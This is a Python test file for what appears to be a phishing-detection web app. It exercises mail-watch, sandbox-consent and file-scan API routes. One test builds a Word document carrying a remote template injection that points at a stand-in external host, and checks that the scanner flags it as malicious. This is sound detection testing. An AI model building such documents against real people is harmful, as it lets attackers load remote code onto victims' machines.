"""The new HTTP routes, run against the real request handler on a local port."""
import json
import threading
import urllib.request
from http.server import ThreadingHTTPServer
from pathlib import Path

import pytest

import app
from phishguard import mailbox
from tests.test_mailbox import model  # noqa: F401
from tests.test_watcher import LiveIMAP

SAMPLES = Path(__file__).resolve().parent.parent / "samples"


@pytest.fixture
def server(model, monkeypatch):  # noqa: F811
    monkeypatch.setattr(mailbox.imaplib, "IMAP4_SSL", LiveIMAP)
    store = app.Store()
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), app.make_handler(model, store))
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    yield httpd, store
    httpd.shutdown()


def post(httpd, path, body):
    req = urllib.request.Request(f"http://127.0.0.1:{httpd.server_port}{path}", data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


def test_realtime_watch_flow(server):
    httpd, store = server
    s = mailbox.MailSession("gmail", "me@gmail.com")
    s.login_password("app-password")
    token = store.add(s)
    code, st = post(httpd, "/api/mail/watch", {"session": token, "on": True})
    assert code == 200 and st["watching"]
    s.imap.mail[b"3"] = (SAMPLES / "phishing_example.eml").read_bytes()
    store.watchers[token].check()                     # don't wait a minute for the thread
    code, st = post(httpd, "/api/mail/events", {"session": token, "after": 0})
    assert code == 200 and [e["label"] for e in st["events"]] == ["Phishing"]
    code, st = post(httpd, "/api/mail/watch", {"session": token, "on": False})
    assert not st["watching"] and token not in store.watchers
    post(httpd, "/api/mail/disconnect", {"session": token})
    assert post(httpd, "/api/mail/events", {"session": token})[0] == 400


def test_sandbox_upload_needs_consent(server, monkeypatch):
    httpd, _ = server
    monkeypatch.setenv("PHISHGUARD_HA_API_KEY", "k")
    code, res = post(httpd, "/api/sandbox/submit", {"filename": "a.pdf", "data": "JVBERg=="})
    assert code == 400 and "agree" in res["error"]


def test_exploit_file_through_api(server):
    import base64
    from tests.test_exploits import docx, rels
    data = docx({"word/_rels/settings.xml.rels": rels(("attachedTemplate", "http://203.0.113.5/t.dotm", ' TargetMode="External"'))})
    code, res = post(server[0], "/api/scan-file", {"filename": "cv.docx", "data": base64.b64encode(data).decode()})
    assert code == 200 and res["verdict"] == "Malicious"
    assert any(f["name"] == "Remote template injection" for f in res["flags"]) and res["sandbox"] is None
